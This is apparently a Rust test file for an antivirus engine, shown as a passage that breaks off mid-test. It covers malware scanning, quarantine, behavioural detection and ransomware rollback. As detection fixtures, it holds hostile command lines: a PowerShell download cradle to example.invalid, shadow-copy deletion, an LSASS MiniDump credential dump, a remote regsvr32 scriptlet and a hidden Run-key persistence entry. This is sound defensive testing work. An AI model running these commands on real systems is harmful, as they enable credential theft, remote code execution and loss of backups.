mod common;

use std::fs;
use std::path::Path;

use common::{
    build_clean_pe64, build_injection_pe64, build_packed_rwx_pe64, build_synthetic_zip_bomb,
    build_zip_with_entries, encode_powershell_b64,
};
use rubber::behavior::is_protected_process;
use rubber::hardening::is_dpapi_sealed;
use rubber::ransomware::CANARY_NAMES;
use rubber::signatures::{decode_eicar_for_test, hex_encode, sha256_bytes, SYNTHETIC_TEST_MARKER_PARTS};
use rubber::{
    audit_scheduled_tasks, dpapi_protect, dpapi_unprotect, evaluate_connection,
    evaluate_persistence_entry, evaluate_powershell_scriptblock, evaluate_process,
    find_locking_pids, generate_rule_keypair, harden_directory_acl, load_rules_dir,
    query_service_status, sign_rules_file, snapshot_processes, snapshot_tcp_connections,
    start_dashboard, verify_or_seal_binary_integrity, verify_rules_file, BehaviorAlert,
    BehaviorConfig, BehaviorMonitor, EventHub, ExclusionStore, ExternalIpRule, HashFeedDb,
    IntegrityStatus, PersistenceEntry, ProcessInfo, QuarantineVault, RansomwareAlert,
    RansomwareConfig, RansomwareGuard, RealtimeShield, ScanCache, ScanConfig, ScanEngine,
    Severity, ShieldEvent, TcpConnection, TrustStatus, WatchConfig, SYNTHETIC_TEST_C2_IP,
};

#[test]
fn clean_files_produce_zero_false_positives() {
    let engine = ScanEngine::new();
    let cfg = ScanConfig::default();

    let v_txt = engine.scan_bytes(
        Path::new("C:\\Users\\Dev\\Documents\\readme.txt"),
        b"Regular engineering documentation with no threats.",
        &cfg,
    );
    assert_eq!(v_txt.severity, Severity::Clean);
    assert_eq!(v_txt.score, 0);

    let v_pe = engine.scan_bytes(
        Path::new("C:\\Program Files\\MyApp\\app.exe"),
        &build_clean_pe64(),
        &cfg,
    );
    assert_eq!(v_pe.severity, Severity::Clean, "findings: {:?}", v_pe.findings);
    assert_eq!(v_pe.score, 0);

    // Regression: compressed GUI assets in .rsrc must not trigger packing heuristics.
    let high_ent_rsrc = common::deterministic_high_entropy_bytes(16 * 1024, 0x12345);
    let pe_with_rsrc = common::build_synthetic_pe64(
        ".rsrc",
        0x4000_0040, // CNT_INIT_DATA | MEM_READ (not executable)
        &high_ent_rsrc,
        "KERNEL32.dll",
        &["IsDebuggerPresent", "OutputDebugStringA", "ExitProcess"],
        0x0,
    );
    let v_rsrc = engine.scan_bytes(
        Path::new("C:\\Program Files\\MyApp\\gui.exe"),
        &pe_with_rsrc,
        &cfg,
    );
    assert_eq!(v_rsrc.severity, Severity::Clean, "findings: {:?}", v_rsrc.findings);
    assert_eq!(v_rsrc.score, 0);
}

#[test]
fn detects_eicar_by_hash_and_pattern_in_memory() {
    let engine = ScanEngine::new();
    let cfg = ScanConfig::default();
    let eicar = decode_eicar_for_test();
    assert_eq!(eicar.len(), 68);

    let v = engine.scan_bytes(Path::new("eicar.com"), &eicar, &cfg);
    assert_eq!(v.severity, Severity::Malicious);
    assert_eq!(v.score, 100);
    assert!(v.findings.iter().any(|f| f.rule_id == "SIG.EICAR_HASH"));
    assert!(v.findings.iter().any(|f| f.rule_id == "SIG.EICAR_PATTERN"));
}

#[test]
fn detects_packed_rwx_and_injection_pe_heuristics() {
    let engine = ScanEngine::new();
    let cfg = ScanConfig::default();

    let v_packed = engine.scan_bytes(
        Path::new("C:\\Users\\User\\Downloads\\packed_stub.exe"),
        &build_packed_rwx_pe64(),
        &cfg,
    );
    assert_eq!(v_packed.severity, Severity::Malicious);
    assert!(v_packed.findings.iter().any(|f| f.rule_id == "PE.HIGH_ENTROPY"));
    assert!(v_packed.findings.iter().any(|f| f.rule_id == "PE.PACKER_SECTION"));
    assert!(v_packed.findings.iter().any(|f| f.rule_id == "PE.RWX_SECTION"));

    let v_inj = engine.scan_bytes(
        Path::new("C:\\Users\\User\\Temp\\helper.exe"),
        &build_injection_pe64(),
        &cfg,
    );
    assert_eq!(v_inj.severity, Severity::Malicious);
    assert!(v_inj.findings.iter().any(|f| f.rule_id == "PE.INJECTION_COMBO"));
    assert!(v_inj.findings.iter().any(|f| f.rule_id == "PE.ANTI_DEBUG_COMBO"));
    assert!(v_inj.findings.iter().any(|f| f.rule_id == "PE.UNSIGNED_DROP_PATH"));
}

#[test]
fn detects_extension_spoofing_and_rlo_masquerading() {
    let engine = ScanEngine::new();
    let cfg = ScanConfig::default();

    let v_pdf_pe = engine.scan_bytes(Path::new("invoice.pdf"), &build_clean_pe64(), &cfg);
    assert_eq!(v_pdf_pe.severity, Severity::Suspicious);
    assert!(v_pdf_pe.findings.iter().any(|f| f.rule_id == "SPOOF.PE_AS_DOCUMENT"));

    let v_double = engine.scan_bytes(Path::new("salary.xlsx.exe"), b"stub", &cfg);
    assert_eq!(v_double.severity, Severity::Suspicious);
    assert!(v_double.findings.iter().any(|f| f.rule_id == "SPOOF.DOUBLE_EXTENSION"));

    let v_rlo = engine.scan_bytes(Path::new("photo_\u{202E}gpj.exe"), b"stub", &cfg);
    assert_eq!(v_rlo.severity, Severity::Malicious);
    assert!(v_rlo.findings.iter().any(|f| f.rule_id == "SPOOF.RLO_FILENAME"));
}

#[test]
fn decodes_obfuscated_base64_powershell_payload() {
    let engine = ScanEngine::new();
    let cfg = ScanConfig::default();

    let hidden_cmd = "IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/s.ps1'); vssadmin delete shadows /all /quiet";
    let b64 = encode_powershell_b64(hidden_cmd);
    let script = format!("powershell -nop -w hidden -ep bypass -enc {b64}");

    let v = engine.scan_bytes(Path::new("update.ps1"), script.as_bytes(), &cfg);
    assert_eq!(v.severity, Severity::Malicious);
    assert!(v.findings.iter().any(|f| f.rule_id == "SCRIPT.DOWNLOAD_CRADLE"));
    assert!(v.findings.iter().any(|f| f.rule_id == "SCRIPT.SHADOWCOPY_DELETE"));
    assert!(v.findings.iter().any(|f| f.rule_id == "SCRIPT.OBFUSCATED_BASE64_PAYLOAD"));
}

#[test]
fn scans_nested_archives_and_stops_zip_bombs_safely() {
    let engine = ScanEngine::new();
    let cfg = ScanConfig::default();

    let marker = format!(
        "prefix-{}{}-suffix",
        SYNTHETIC_TEST_MARKER_PARTS.0, SYNTHETIC_TEST_MARKER_PARTS.1
    );
    let inner = build_zip_with_entries(&[("payload.txt", marker.as_bytes())]);
    let outer = build_zip_with_entries(&[("nested.zip", &inner)]);

    let v_nested = engine.scan_bytes(Path::new("bundle.zip"), &outer, &cfg);
    assert_eq!(v_nested.severity, Severity::Malicious);
    assert!(v_nested.findings.iter().any(|f| f.rule_id == "SIG.RUBBER_TEST"));

    // Synthetic 40 MiB zero-filled zip bomb (~40 KiB compressed) must be caught cleanly.
    let bomb = build_synthetic_zip_bomb();
    assert!(bomb.len() < 100_000, "bomb fixture should be tiny compressed");
    let v_bomb = engine.scan_bytes(Path::new("bomb.zip"), &bomb, &cfg);
    assert_eq!(v_bomb.severity, Severity::Malicious);
    assert!(v_bomb.findings.iter().any(|f| f.rule_id == "ARCHIVE.ZIP_BOMB"));
}

#[test]
fn parallel_directory_scan_and_streaming_large_file_path() {
    let tmp = std::env::temp_dir().join(format!("rubber_av_test_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(tmp.join("sub")).expect("create temp test dir");

    let marker = format!(
        "{}{}",
        SYNTHETIC_TEST_MARKER_PARTS.0, SYNTHETIC_TEST_MARKER_PARTS.1
    );
    fs::write(tmp.join("clean.txt"), b"clean document").unwrap();
    fs::write(tmp.join("sub").join("marker.bin"), marker.as_bytes()).unwrap();
    fs::write(tmp.join("sub").join("packed.exe"), build_packed_rwx_pe64()).unwrap();

    let mut big_buf = vec![b'A'; 200_000];
    big_buf.extend_from_slice(marker.as_bytes());
    fs::write(tmp.join("streamed.dat"), &big_buf).unwrap();

    let engine = ScanEngine::new();
    let cfg = ScanConfig {
        max_in_memory_bytes: 128 * 1024,
        ..Default::default()
    };

    let (verdicts, errors) = engine.scan_path(&tmp, &cfg);
    let _ = fs::remove_dir_all(&tmp);

    assert!(errors.is_empty(), "unexpected scan errors: {errors:?}");
    assert_eq!(verdicts.len(), 4);
    assert_eq!(
        verdicts.iter().filter(|v| v.severity == Severity::Malicious).count(),
        3,
        "verdicts: {verdicts:#?}"
    );
    assert_eq!(
        verdicts.iter().filter(|v| v.severity == Severity::Clean).count(),
        1
    );
}

#[test]
fn ntfs_cache_hits_and_invalidates_only_modified_files() {
    let tmp = std::env::temp_dir().join(format!("rubber_cache_test_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).expect("create temp dir");

    let clean_path = tmp.join("clean.txt");
    let threat_path = tmp.join("marker.dat");
    let cache_path = std::env::temp_dir().join(format!("rubber_cache_db_{}.redb", std::process::id()));
    let _ = fs::remove_file(&cache_path);

    let marker = format!(
        "{}{}",
        SYNTHETIC_TEST_MARKER_PARTS.0, SYNTHETIC_TEST_MARKER_PARTS.1
    );
    fs::write(&clean_path, b"unchanged content").unwrap();
    fs::write(&threat_path, marker.as_bytes()).unwrap();

    let engine = ScanEngine::new();
    let cfg = ScanConfig::default();
    let cache = ScanCache::open(&cache_path).expect("open cache");

    let (v1, errs1) = engine.scan_path_cached(&tmp, &cfg, Some(&cache));
    assert!(errs1.is_empty());
    assert_eq!(v1.len(), 2);
    assert!(v1.iter().all(|v| !v.from_cache));

    let (v2, _) = engine.scan_path_cached(&tmp, &cfg, Some(&cache));
    let clean_v2 = v2.iter().find(|v| v.path == clean_path).unwrap();
    let threat_v2 = v2.iter().find(|v| v.path == threat_path).unwrap();
    assert!(clean_v2.from_cache);
    assert_eq!(clean_v2.severity, Severity::Clean);
    assert!(threat_v2.from_cache);
    assert_eq!(threat_v2.severity, Severity::Malicious);

    fs::write(&clean_path, b"modified content with different length!").unwrap();
    let (v3, _) = engine.scan_path_cached(&tmp, &cfg, Some(&cache));
    let clean_v3 = v3.iter().find(|v| v.path == clean_path).unwrap();
    let threat_v3 = v3.iter().find(|v| v.path == threat_path).unwrap();
    assert!(!clean_v3.from_cache, "modified file must invalidate cache");
    assert!(threat_v3.from_cache, "untouched file must stay cached");

    drop(cache);
    let _ = fs::remove_file(&cache_path);
    let _ = fs::remove_dir_all(&tmp);
}

#[cfg(windows)]
#[test]
fn authenticode_verifies_signed_binaries_and_catches_tampering() {
    let engine = ScanEngine::new();
    let cfg = ScanConfig::default();

    let notepad = Path::new(r"C:\Windows\System32\notepad.exe");
    if notepad.exists() {
        let trust = rubber::trust::verify_authenticode(notepad, None, false);
        assert_eq!(trust, TrustStatus::Verified, "notepad.exe should verify via Windows catalog");
    }

    let signed_sample = Path::new(r"d:\Project AV\App\agentcontroller.exe");
    if signed_sample.exists() {
        let v_legit = engine.scan_file(signed_sample, &cfg).expect("scan signed sample");
        assert_eq!(v_legit.trust, TrustStatus::Verified);
        assert_eq!(v_legit.severity, Severity::Clean);

        let tmp_copy = std::env::temp_dir().join(format!("rubber_tamper_{}.exe", std::process::id()));
        let mut bytes = fs::read(signed_sample).expect("read signed sample");
        bytes[0x1000] ^= 0xFF;
        fs::write(&tmp_copy, &bytes).expect("write tampered copy");

        let v_tampered = engine.scan_file(&tmp_copy, &cfg).expect("scan tampered copy");
        let _ = fs::remove_file(&tmp_copy);

        assert_eq!(v_tampered.trust, TrustStatus::Tampered);
        assert!(v_tampered.findings.iter().any(|f| f.rule_id == "TRUST.TAMPERED_SIGNATURE"));
        assert!(v_tampered.severity >= Severity::Suspicious);
    }

    let tmp_unsigned = std::env::temp_dir().join(format!("rubber_unsigned_{}.exe", std::process::id()));
    fs::write(&tmp_unsigned, build_clean_pe64()).unwrap();
    let v_unsigned = engine.scan_file(&tmp_unsigned, &cfg).expect("scan unsigned PE");
    let _ = fs::remove_file(&tmp_unsigned);
    assert_eq!(v_unsigned.trust, TrustStatus::Unsigned);
}

#[test]
fn quarantine_encrypts_at_rest_detects_tampering_and_restores_with_exclusion() {
    let base = std::env::temp_dir().join(format!("rubber_quar_test_{}", std::process::id()));
    let _ = fs::remove_dir_all(&base);
    let target_dir = base.join("victim");
    let vault_dir = base.join("vault");
    let excl_path = base.join("exclusions.redb");
    let cache_path = base.join("cache.redb");
    fs::create_dir_all(&target_dir).unwrap();

    let payload = format!(
        "sensitive-sample-{}{}",
        SYNTHETIC_TEST_MARKER_PARTS.0, SYNTHETIC_TEST_MARKER_PARTS.1
    );
    let threat_file = target_dir.join("suspect.bin");
    fs::write(&threat_file, payload.as_bytes()).unwrap();

    let engine = ScanEngine::new();
    let mut cfg = ScanConfig::default();
    let cache = ScanCache::open(&cache_path).unwrap();
    let vault = QuarantineVault::open(&vault_dir).unwrap();
    let excl_store = ExclusionStore::open(&excl_path).unwrap();

    // 1. Scan detects Malicious and populates cache.
    let v1 = engine.scan_file_cached(&threat_file, &cfg, Some(&cache)).unwrap();
    assert_eq!(v1.severity, Severity::Malicious);

    // 2. Quarantine encrypts into vault and removes original file.
    let rec = vault.quarantine_file(&threat_file, &v1).expect("quarantine file");
    assert!(!threat_file.exists(), "original threat file must be removed");
    let blob_path = vault.blob_path(&rec.id);
    let encrypted_blob = fs::read(&blob_path).expect("read encrypted blob");
    assert!(encrypted_blob.starts_with(b"RQV1"));
    assert!(
        !encrypted_blob
            .windows(payload.len())
            .any(|w| w == payload.as_bytes()),
        "quarantined blob must not contain plaintext payload"
    );

    // 3. Flip 1 byte in encrypted blob -> AEAD verification MUST fail and refuse restore.
    let mut tampered = encrypted_blob.clone();
    let last = tampered.len() - 1;
    tampered[last] ^= 0x01;
    fs::write(&blob_path, &tampered).unwrap();
    let err = vault
        .restore(&rec.id, None, false, Some(&excl_store), true)
        .expect_err("tampered vault blob must fail AEAD check");
    assert!(err.contains("AEAD"));
    assert!(!threat_file.exists());

    // Restore valid ciphertext and perform real restore with auto-exclusion.
    fs::write(&blob_path, &encrypted_blob).unwrap();
    let (restored_to, _) = vault
        .restore(&rec.id, None, false, Some(&excl_store), true)
        .expect("restore valid blob");
    assert_eq!(restored_to, threat_file);
    assert_eq!(fs::read(&threat_file).unwrap(), payload.as_bytes());
    assert!(vault.list().unwrap().is_empty());

    // 4. Rescanning with exclusions snapshot MUST treat restored file as Clean/excluded.
    cfg.exclusions = excl_store.snapshot().unwrap();
    let v_after = engine.scan_file_cached(&threat_file, &cfg, Some(&cache)).unwrap();
    assert_eq!(v_after.severity, Severity::Clean);
    assert!(v_after.excluded);

    drop(cache);
    drop(vault);
    drop(excl_store);
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn quarantine_purge_expired_removes_old_entries_and_blobs() {
    let base = std::env::temp_dir().join(format!("rubber_purge_test_{}", std::process::id()));
    let _ = fs::remove_dir_all(&base);
    fs::create_dir_all(&base).unwrap();

    let f = base.join("old_threat.bin");
    let marker = format!("{}{}", SYNTHETIC_TEST_MARKER_PARTS.0, SYNTHETIC_TEST_MARKER_PARTS.1);
    fs::write(&f, marker.as_bytes()).unwrap();

    let engine = ScanEngine::new();
    let v = engine.scan_file(&f, &ScanConfig::default()).unwrap();
    let vault = QuarantineVault::open(&base.join("vault")).unwrap();
    let rec = vault.quarantine_file(&f, &v).unwrap();
    let blob = vault.blob_path(&rec.id);
    assert!(blob.exists());

    // 1-hour retention keeps brand-new item; 0-sec retention purges it cleanly.
    assert_eq!(vault.purge_expired(3600).unwrap(), 0);
    assert_eq!(vault.list().unwrap().len(), 1);
    assert_eq!(vault.purge_expired(0).unwrap(), 1);
    assert!(vault.list().unwrap().is_empty());
    assert!(!blob.exists());

    drop(vault);
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn exclusions_enforce_guardrails_and_prefix_boundaries() {
    let base = std::env::temp_dir().join(format!("rubber_excl_test_{}", std::process::id()));
    let _ = fs::remove_dir_all(&base);
    let safe_dir = base.join("safe");
    let sibling_dir = base.join("safe2");
    fs::create_dir_all(&safe_dir).unwrap();
    fs::create_dir_all(&sibling_dir).unwrap();

    let store = ExclusionStore::open(&base.join("exclusions.redb")).unwrap();

    // Overly broad / unsafe exclusions MUST be rejected.
    assert!(store.add_path(Path::new(r"C:\"), "bad").is_err());
    assert!(store.add_path(Path::new(r"D:"), "bad").is_err());
    assert!(store.add_path(Path::new(r"C:\Users\*"), "bad").is_err());
    assert!(store.add_path(Path::new(r"C:\dev\..\Windows"), "bad").is_err());

    // Valid directory exclusion applies to `safe\` but NOT sibling `safe2\`.
    store.add_path(&safe_dir, "dev fixture").expect("valid exclusion");
    let snap = store.snapshot().unwrap();

    let marker = format!("{}{}", SYNTHETIC_TEST_MARKER_PARTS.0, SYNTHETIC_TEST_MARKER_PARTS.1);
    let in_safe = safe_dir.join("test.bin");
    let in_sibling = sibling_dir.join("test.bin");
    fs::write(&in_safe, marker.as_bytes()).unwrap();
    fs::write(&in_sibling, marker.as_bytes()).unwrap();

    let engine = ScanEngine::new();
    let cfg = ScanConfig {
        exclusions: snap,
        ..Default::default()
    };

    let v_safe = engine.scan_file(&in_safe, &cfg).unwrap();
    let v_sib = engine.scan_file(&in_sibling, &cfg).unwrap();
    assert!(v_safe.excluded && v_safe.severity == Severity::Clean);
    assert!(!v_sib.excluded && v_sib.severity == Severity::Malicious);

    drop(store);
    let _ = fs::remove_dir_all(&base);
}

#[cfg(windows)]
#[test]
fn realtime_shield_detects_drop_rename_and_auto_quarantines() {
    use std::sync::{mpsc, Arc};
    use std::time::{Duration, Instant};

    let base = std::env::temp_dir().join(format!("rubber_rt_test_{}", std::process::id()));
    let _ = fs::remove_dir_all(&base);
    let watch_dir = base.join("watch");
    let sub_dir = watch_dir.join("nested");
    let vault_dir = base.join("vault");
    let cache_path = base.join("cache.redb");
    fs::create_dir_all(&sub_dir).unwrap();

    let engine = Arc::new(ScanEngine::new());
    let cache = Arc::new(ScanCache::open(&cache_path).unwrap());
    let vault = Arc::new(QuarantineVault::open(&vault_dir).unwrap());
    let (ev_tx, ev_rx) = mpsc::channel::<ShieldEvent>();

    let watch_cfg = WatchConfig {
        paths: vec![watch_dir.clone()],
        recursive: true,
        debounce: Duration::from_millis(60),
        auto_quarantine: true,
        ignore_prefixes: vec![vault_dir.clone()],
    };

    let handle = RealtimeShield::start(
        engine,
        ScanConfig::default(),
        watch_cfg,
        Some(Arc::clone(&cache)),
        Some(Arc::clone(&vault)),
        move |ev| {
            let _ = ev_tx.send(ev);
        },
    )
    .expect("start real-time shield");

    let marker = format!(
        "{}{}",
        SYNTHETIC_TEST_MARKER_PARTS.0, SYNTHETIC_TEST_MARKER_PARTS.1
    );

    // 1. Drop a clean file inside a nested subdirectory.
    let clean_path = sub_dir.join("hello.txt");
    fs::write(&clean_path, b"benign user document").unwrap();

    // 2. Simulate rapid multi-write burst for a threat file.
    let burst_path = watch_dir.join("burst_drop.bin");
    for i in 0..8 {
        let mut content = format!("chunk-{i}-");
        if i == 7 {
            content.push_str(&marker);
        }
        fs::write(&burst_path, content.as_bytes()).unwrap();
    }

    // 3. Simulate browser download staging (.crdownload ignored, final rename caught).
    let partial = watch_dir.join("staged.bin.crdownload");
    let final_drop = watch_dir.join("staged.bin");
    fs::write(&partial, marker.as_bytes()).unwrap();
    std::thread::sleep(Duration::from_millis(20));
    fs::rename(&partial, &final_drop).unwrap();

    // Collect events up to 3 seconds until all 3 expected files have been processed.
    let mut events = Vec::new();
    let deadline = Instant::now() + Duration::from_secs(3);
    while events.len() < 3 && Instant::now() < deadline {
        if let Ok(ev) = ev_rx.recv_timeout(Duration::from_millis(100)) {
            events.push(ev);
        }
    }

    let stop_started = Instant::now();
    let stats = handle.stop();
    let stop_ms = stop_started.elapsed().as_millis();
    assert!(stop_ms < 1000, "shield shutdown took too long: {stop_ms}ms");

    let saw_clean = events.iter().any(|e| {
        matches!(
            e,
            ShieldEvent::Scanned { verdict, quarantined_id: None }
            if verdict.path == clean_path && verdict.severity == Severity::Clean
        )
    });
    let saw_burst_quarantined = events.iter().any(|e| {
        matches!(
            e,
            ShieldEvent::Scanned { verdict, quarantined_id: Some(_) }
            if verdict.path == burst_path && verdict.severity == Severity::Malicious
        )
    });
    let saw_rename_quarantined = events.iter().any(|e| {
        matches!(
            e,
            ShieldEvent::Scanned { verdict, quarantined_id: Some(_) }
            if verdict.path == final_drop && verdict.severity == Severity::Malicious
        )
    });

    assert!(saw_clean, "expected clean scan event, got: {events:#?}");
    assert!(saw_burst_quarantined, "expected burst drop quarantined, got: {events:#?}");
    assert!(saw_rename_quarantined, "expected renamed drop quarantined, got: {events:#?}");
    assert!(clean_path.exists());
    assert!(!burst_path.exists(), "burst threat should be removed after quarantine");
    assert!(!final_drop.exists(), "renamed threat should be removed after quarantine");
    assert_eq!(stats.files_quarantined, 2);
    assert_eq!(stats.errors, 0);
    assert_eq!(vault.list().unwrap().len(), 2);

    drop(cache);
    drop(vault);
    let _ = fs::remove_dir_all(&base);
}

#[test]
fn behavioral_engine_catches_lolbins_office_chains_lsass_and_persistence() {
    // 1. Benign process produces no alert.
    let benign = ProcessInfo {
        pid: 4000,
        parent_pid: 1000,
        exe_name: "notepad.exe".to_string(),
        parent_name: Some("explorer.exe".to_string()),
        image_path: Some(Path::new(r"C:\Windows\System32\notepad.exe").to_path_buf()),
        command_line: Some(r"C:\Windows\System32\notepad.exe notes.txt".to_string()),
    };
    assert!(evaluate_process(&benign).is_none());

    // 2. Office spawning Base64-encoded PowerShell download cradle.
    let b64 = encode_powershell_b64("IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/p.ps1')");
    let office_ps = ProcessInfo {
        pid: 4001,
        parent_pid: 2000,
        exe_name: "powershell.exe".to_string(),
        parent_name: Some("WINWORD.EXE".to_string()),
        image_path: Some(Path::new(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe").to_path_buf()),
        command_line: Some(format!("powershell.exe -nop -w hidden -ep bypass -enc {b64}")),
    };
    let a_ps = evaluate_process(&office_ps).expect("office -> encoded ps must alert");
    assert_eq!(a_ps.severity, Severity::Malicious);
    assert!(a_ps.findings.iter().any(|f| f.rule_id == "BEH.OFFICE_SPAWN_SHELL"));
    assert!(a_ps.findings.iter().any(|f| f.rule_id == "BEH.PS_DOWNLOAD_CRADLE"));
    assert!(a_ps.findings.iter().any(|f| f.rule_id == "BEH.ENCODED_CMDLINE_PAYLOAD"));

    // 3. LSASS credential dump via comsvcs.dll MiniDump.
    let lsass_dump = ProcessInfo {
        pid: 4002,
        parent_pid: 3000,
        exe_name: "rundll32.exe".to_string(),
        parent_name: Some("cmd.exe".to_string()),
        image_path: None,
        command_line: Some(r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 dump.bin full".to_string()),
    };
    let a_dump = evaluate_process(&lsass_dump).expect("lsass minidump must alert");
    assert_eq!(a_dump.severity, Severity::Malicious);
    assert!(a_dump.findings.iter().any(|f| f.rule_id == "BEH.CRED_LSASS_DUMP"));

    // 4. Shadow copy destruction & Squiblydoo regsvr32.
    let vss = ProcessInfo {
        pid: 4003,
        parent_pid: 3000,
        exe_name: "vssadmin.exe".to_string(),
        parent_name: Some("cmd.exe".to_string()),
        image_path: None,
        command_line: Some("vssadmin delete shadows /all /quiet".to_string()),
    };
    assert_eq!(evaluate_process(&vss).unwrap().severity, Severity::Malicious);

    let squibly = ProcessInfo {
        pid: 4004,
        parent_pid: 3000,
        exe_name: "regsvr32.exe".to_string(),
        parent_name: Some("explorer.exe".to_string()),
        image_path: None,
        command_line: Some("regsvr32.exe /s /n /u /i:https://example.invalid/a.sct scrobj.dll".to_string()),
    };
    assert_eq!(evaluate_process(&squibly).unwrap().severity, Severity::Malicious);

    // 5. High-risk Registry Run persistence entry.
    let persist = evaluate_persistence_entry(&PersistenceEntry {
        key_path: r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run".to_string(),
        value_name: "SysUpdater".to_string(),
        value_data: format!(r"powershell.exe -w hidden -enc {b64}"),
    });
    assert_eq!(persist.severity, Severity::Malicious);
    assert!(persist.findings.iter().any(|f| f.rule_id == "BEH.PERSISTENCE_RUN_KEY"));
    assert!(persist.findings.iter().any(|f| f.rule_id == "BEH.PERSISTENCE_LOLBIN"));

    // 6. Protected OS process guardrails.
    assert!(is_protected_process(4, "System"));
    assert!(is_protected_process(500, "lsass.exe"));
    assert!(is_protected_process(1200, "explorer.exe"));
    assert!(is_protected_process(std::process::id(), "synthetic_harness.exe"));
    assert!(!is_protected_process(9999, "rogue_dropper.exe"));
}

#[cfg(windows)]
#[test]
fn live_process_snapshot_and_behavior_monitor_capture_real_cmdline() {
    use std::process::Command;
    use std::sync::mpsc;
    use std::time::{Duration, Instant};

    // 1. Live snapshot must see our own test runner with full image path & command line.
    let procs = snapshot_processes().expect("snapshot running processes");
    let my_pid = std::process::id();
    let me = procs
        .iter()
        .find(|p| p.pid == my_pid)
        .expect("current test process must appear in snapshot");
    assert!(me.image_path.is_some(), "expected full image path for current process");
    assert!(me.command_line.is_some(), "expected NtQueryInformationProcess cmdline");

    // 2. Start live BehaviorMonitor and spawn a harmless `cmd /c rem ...` child carrying a LOLBin token.
    let (tx, rx) = mpsc::channel::<BehaviorAlert>();
    let monitor = BehaviorMonitor::start(
        BehaviorConfig {
            poll_interval: Duration::from_millis(50),
            watch_registry: false,
            auto_terminate: false,
            audit_existing: false,
        },
        move |alert| {
            let _ = tx.send(alert);
        },
    )
    .expect("start behavior monitor");

    let mut child = Command::new("cmd.exe")
        .args(["/c", "ping -n 2 127.0.0.1 >nul & rem certutil -urlcache"])
        .spawn()
        .expect("spawn benign cmd test child");
    let child_pid = child.id();

    let mut caught = None;
    let deadline = Instant::now() + Duration::from_secs(3);
    while Instant::now() < deadline {
        if let Ok(alert) = rx.recv_timeout(Duration::from_millis(100))
            && alert.pid == Some(child_pid) {
                caught = Some(alert);
                break;
            }
    }

    let _ = child.wait();
    let stats = monitor.stop();

    let alert = caught.expect("live BehaviorMonitor should detect spawned child cmdline");
    assert!(
        alert.findings.iter().any(|f| f.rule_id == "BEH.LOLBIN_CERTUTIL"),
        "unexpected findings: {:?}",
        alert.findings
    );
    assert!(stats.processes_observed >= 1);
}

#[cfg(windows)]
#[test]
fn ransomware_guard_detects_entropy_burst_and_canary_and_rolls_back_files() {
    use std::sync::mpsc;
    use std::time::{Duration, Instant};

    let base = std::env::temp_dir().join(format!("rubber_rw_test_{}", std::process::id()));
    let _ = fs::remove_dir_all(&base);
    let docs_dir = base.join("docs");
    let backup_dir = base.join("backup");
    fs::create_dir_all(&docs_dir).unwrap();

    // Create 6 low-entropy user documents.
    let mut originals = Vec::new();
    for i in 0..6 {
        let p = docs_dir.join(format!("report_{i}.txt"));
        let content = format!(
            "Quarterly financial report #{i}. Normal repeating text line.\n"
        )
        .repeat(40);
        fs::write(&p, content.as_bytes()).unwrap();
        originals.push((p, content.into_bytes()));
    }

    let (tx, rx) = mpsc::channel::<RansomwareAlert>();
    let cfg = RansomwareConfig {
        protected_dirs: vec![docs_dir.clone()],
        backup_dir: backup_dir.clone(),
        plant_canaries: true,
        auto_rollback: true,
        freeze_offenders: false,
        burst_threshold: 4,
        burst_window: Duration::from_secs(5),
        max_backup_file_bytes: 5 * 1024 * 1024,
        max_total_backup_bytes: 32 * 1024 * 1024,
    };

    let (handle, _vault) = RansomwareGuard::start(cfg, move |alert| {
        let _ = tx.send(alert);
    })
    .expect("start ransomware guard");

    let canary = docs_dir.join(CANARY_NAMES[0]);
    assert!(canary.exists(), "hidden canary file must be planted");

    // 1. Simulate high-entropy ransomware encryption burst across 5 documents.
    for (idx, (p, _)) in originals.iter().take(5).enumerate() {
        let encrypted_sim = common::deterministic_high_entropy_bytes(4096, 0xBAD0_0000 + idx as u64);
        fs::write(p, &encrypted_sim).unwrap();
    }

    let mut burst_alert = None;
    let deadline = Instant::now() + Duration::from_secs(4);
    while Instant::now() < deadline {
        if let Ok(a) = rx.recv_timeout(Duration::from_millis(100))
            && a.rule_id == "RANSOM.ENTROPY_BURST" {
                burst_alert = Some(a);
                break;
            }
    }
    let alert1 = burst_alert.expect("expected RANSOM.ENTROPY_BURST alert");
    assert!(
        alert1.restored_files.len() >= 4,
        "expected automatic rollback of encrypted docs, got: {:?}",
        alert1.restored_files
    );
    for (p, orig_bytes) in originals.iter().take(5) {
        assert_eq!(
            fs::read(p).unwrap(),
            *orig_bytes,
            "document '{}' must be restored byte-for-byte",
            p.display()
        );
    }

    // 2. Simulate canary tampering + ransomware extension rename.
    let locked_copy = docs_dir.join("report_5.txt.locked");
    fs::rename(&originals[5].0, &locked_copy).unwrap();
    fs::write(&canary, b"encrypted-canary-data").unwrap();

    let mut canary_alert = None;
    let deadline2 = Instant::now() + Duration::from_secs(4);
    while Instant::now() < deadline2 {
        if let Ok(a) = rx.recv_timeout(Duration::from_millis(100))
            && a.rule_id == "RANSOM.CANARY_TRIPPED" {
                canary_alert = Some(a);
                break;
            }
    }
    let alert2 = canary_alert.expect("expected RANSOM.CANARY_TRIPPED alert");
    assert!(
        alert2.restored_files.contains(&originals[5].0),
        "renamed doc should be restored on canary trip"
    );
    assert_eq!(fs::read(&originals[5].0).unwrap(), originals[5].1);

    let stats = handle.stop();
    assert!(!canary.exists(), "canaries must be cleaned up on graceful stop");
    assert_eq!(stats.files_backed_up, 6);
    assert!(stats.alerts_triggered >= 2);

    let _ = fs::remove_dir_all(&base);
}

#[cfg(windows)]
#[test]
fn hardening_dpapi_acl_and_binary_integrity_verification() {
    let base = std::env::temp_dir().join(format!("rubber_hard_test_{}", std::process::id()));
    let _ = fs::remove_dir_all(&base);
    fs::create_dir_all(&base).unwrap();

    // 1. DPAPI seal & unseal roundtrip.
    let secret = b"top-secret-32-byte-vault-key-123";
    let sealed = dpapi_protect(secret).expect("dpapi protect");
    assert!(is_dpapi_sealed(&sealed));
    assert_ne!(&sealed[4..], secret);
    assert_eq!(dpapi_unprotect(&sealed).expect("dpapi unprotect"), secret);

